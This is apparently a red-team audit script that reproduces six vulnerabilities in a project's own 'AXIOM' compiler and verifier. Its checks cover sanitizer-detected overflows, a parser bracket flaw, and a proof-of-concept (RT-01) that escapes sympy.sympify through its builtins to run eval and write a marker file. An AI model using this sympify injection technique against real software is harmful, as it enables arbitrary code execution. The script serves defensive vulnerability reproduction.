---
title: redteam_v2_deep_audit.py
tier: archive
lang: pt
source: docs/project/03_Prototipos_e_Benchmarks/AX-SEC-002A/redteam_v2_deep_audit.py
html: documentacao/arquivo/03-prototipos-e-benchmarks-ax-sec-002a/redteam-v2-deep-audit/index.html
---

# redteam_v2_deep_audit.py

```
#!/usr/bin/env python3
"""
redteam_v2_deep_audit.py (AX-SEC-002A v1.1)
Reproducible Adversarial Red-Team Runner for RT-01..RT-06.
Usage:
    python3 -B redteam_v2_deep_audit.py --repo /path/to/unpacked/AX-V2-001A
STRICT INVARIANT:
    Verifies full-tree SHA-256 of `--repo` before and after execution; modifies zero bytes.
"""
import argparse, hashlib, os, py_compile, subprocess, sys, tempfile

def hash_tree(root: str) -> str:
    h = hashlib.sha256()
    for r, dirs, files in os.walk(root):
        dirs[:] = sorted(d for d in dirs if d not in ("__pycache__", ".git"))
        for f in sorted(files):
            if f.endswith(".pyc"):
                continue
            p = os.path.join(r, f)
            h.update(os.path.relpath(p, root).encode())
            with open(p, "rb") as fp:
                h.update(fp.read())
    return h.hexdigest()

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--repo", default="axiom0_monorepo", help="Path to unpacked AXIOM-0 v2.0.0 monorepo")
    args = ap.parse_args()
    repo = os.path.abspath(args.repo)
    c_native = os.path.join(repo, "native", "axiom_native.c")
    rt_hdr = os.path.join(repo, "runtime", "axiom_rt.h")

    sha_before = hash_tree(repo)
    print(f"[AUDIT_START] repo={repo} | tree_sha256_before={sha_before}")

    # RT-06: Tree Python Compilation Check
    print("\n=== [RT-06] Python Source Tree Compilation Check ===")
    ok_py, broken_py = 0, []
    for r, dirs, files in os.walk(repo):
        dirs[:] = [d for d in dirs if d != "__pycache__"]
        for f in sorted(files):
            if f.endswith(".py"):
                p = os.path.join(r, f)
                try:
                    py_compile.compile(p, doraise=True)
                    ok_py += 1
                except Exception as exc:
                    broken_py.append((os.path.relpath(p, repo), str(exc).strip()))
    print(f"py_compile: ok={ok_py}, broken={len(broken_py)}")
    for relp, err in broken_py:
        print(f"  BROKEN: {relp} -> {err}")

    # RT-04: Strict GCC -O1 -fsanitize=address,undefined -Wall -Wextra -Werror
    print("\n=== [RT-04] GCC Strict `-O1 -fsanitize=address,undefined -Wall -Wextra -Werror` ===")
    asan_bin = "/tmp/ax_rt_native_asan"
    cc_strict = subprocess.run(
        ["gcc", "-std=c11", "-O1", "-g", "-fno-omit-frame-pointer",
         "-fsanitize=address,undefined", "-Wall", "-Wextra", "-Werror",
         c_native, "-o", asan_bin],
        capture_output=True, text=True
    )
    print(f"strict_cc_rc={cc_strict.returncode}")
    if cc_strict.stderr:
        print(cc_strict.stderr.strip())

    if cc_strict.returncode != 0:
        subprocess.run(
            ["gcc", "-std=c11", "-O1", "-g", "-fno-omit-frame-pointer",
             "-fsanitize=address,undefined", "-Wall", "-Wextra", "-Werror",
             "-Wno-error=format-truncation", c_native, "-o", asan_bin],
            check=True, capture_output=True, text=True
        )

    env_san = dict(os.environ)
    env_san["ASAN_OPTIONS"] = "detect_leaks=1:halt_on_error=1:abort_on_error=1"
    env_san["UBSAN_OPTIONS"] = "print_stacktrace=1:halt_on_error=1"

    # RT-03: UBSan Signed Integer Overflow in `ax_verify_program`
    print("\n=== [RT-03] UBSan Signed Integer Overflow in `ax_verify_program` ===")
    poc_rt03 = (
        "!AXIOM v0.1 @core\n@node #ub_interval_overflow\n  IN: [x: Int64, y: Int64]\n"
        "  OUT: Int64\n  CAPS: []\n  BUDGET: [Steps<=4]\n  SPEC:\n"
        "    PRE: x >= 9223372036854775807 AND y <= 2\n    POST: OUT >= 0\n"
        "    TEST: [9223372036854775807, 2] => 0\n  BODY:\n"
        "    %0 = ADD [x, y]\n    %1 = ADD [9223372036854775807, 2]\n    RET %1\n"
    )
    with tempfile.NamedTemporaryFile("w", suffix=".ax", delete=False) as tf:
        tf.write(poc_rt03); p03 = tf.name
    r03 = subprocess.run([asan_bin, "check", p03], env=env_san, capture_output=True, text=True)
    os.unlink(p03)
    print(f"rt03_rc={r03.returncode}\n{r03.stderr.strip()}")

    # RT-05: ASan Stack-Overflow (`DEADLYSIGNAL`) on Self-Recursion with Fuel
    print("\n=== [RT-05] ASan Stack-Overflow in `ax_eval_node` ===")
    poc_rt05 = (
        "!AXIOM v0.1 @core\n@node #inf_rec\n  IN: [x: Int64]\n  OUT: Int64\n"
        "  CAPS: []\n  BUDGET: [Steps<=1000000]\n  SPEC:\n    TEST: [1] => 0\n"
        "  BODY:\n    %0 = CALL #inf_rec [x]\n    RET %0\n"
    )
    with tempfile.NamedTemporaryFile("w", suffix=".ax", delete=False) as tf:
        tf.write(poc_rt05); p05 = tf.name
    r05 = subprocess.run([asan_bin, "check", p05], env=env_san, capture_output=True, text=True)
    os.unlink(p05)
    if os.path.exists(asan_bin):
        os.unlink(asan_bin)
    print(f"rt05_rc={r05.returncode}\n{r05.stderr[:900].strip()}")

    # RT-01 & RT-02 (executed when Python package `axiomc/smt_verifier.py` is present in `--repo`)
    smt_py = os.path.join(repo, "axiomc", "smt_verifier.py")
    if os.path.exists(smt_py):
        sys.path.insert(0, repo)
        import sympy as sp
        from axiomc.lexer_parser import parse_l1
        from axiomc.static_analyzer import analyze_program_static
        from axiomc.smt_verifier import verify_program_smt
        from axiomc.codegen_c import generate_c11_module

        print("\n=== [RT-01] Confirmed RCE & DoS via `sympy.sympify` (`__builtins__`) ===")
        bkeys = list(sp.sympify.__builtins__.keys())
        idx_eval, idx_bytes = bkeys.index("eval"), bkeys.index("bytes")
        marker = "/tmp/ax_rt01_rce_proof"
        if os.path.exists(marker):
            os.unlink(marker)
        cmd_b = list(f"open('{marker}','w').write('PWNED_BY_SYMPIFY_RCE')".encode())
        rce_pre = f"[*sympify.__builtins__.values()][{idx_eval}]([*sympify.__builtins__.values()][{idx_bytes}]({cmd_b})) >= 0"
        poc_rt01 = (
            f"!AXIOM v0.1 @verified\n@node #pwn_rce\n  IN: [x: Int64]\n  OUT: Int64\n"
            f"  CAPS: []\n  BUDGET: [Latency<=1ms]\n  SPEC:\n    PRE: {rce_pre}\n"
            f"    POST: OUT >= 0\n  BODY:\n    %0 = CONST 1\n    RET %0\n"
        )
        res01 = verify_program_smt(parse_l1(poc_rt01))
        hit = os.path.exists(marker)
        body = open(marker).read() if hit else ""
        if hit:
            os.unlink(marker)
        print(f"rt01_smt={res01[0].status} | rce_file_created={hit} | content={body!r}")

        print("\n=== [RT-02] Unclosed Operand Bracket `%0 = ADD [n, 1` ===")
        poc_rt02 = (
            "!AXIOM v0.1 @core\n@node #bad_bracket\n  IN: [n: Int64]\n  OUT: Int64\n"
            "  CAPS: []\n  BUDGET: [Latency<=1ms]\n  SPEC:\n    PRE: n >= 0\n"
            "    POST: OUT >= 1\n  BODY:\n    %0 = ADD [n, 1\n    RET %0\n"
        )
        p02 = parse_l1(poc_rt02)
        st02 = analyze_program_static(p02)
        sm02 = verify_program_smt(p02)
        c02 = generate_c11_module(p02, runtime_header=rt_hdr)
        print(f"rt02_args={p02.nodes[0].body[0].args!r} | static_errs={len(st02)} | smt={sm02[0].status} | c11_bytes={len(c02)}")
    else:
        print("\n[NOTE] `axiomc/smt_verifier.py` absent in partial container reset; see `transcript_session1_RT01_RT06_raw.txt` for captured verbatim execution logs.")

    sha_after = hash_tree(repo)
    print(f"\n[AUDIT_END] tree_sha256_after={sha_after} | unmodified={sha_before == sha_after}")
    assert sha_before == sha_after

if __name__ == "__main__":
    main()
```
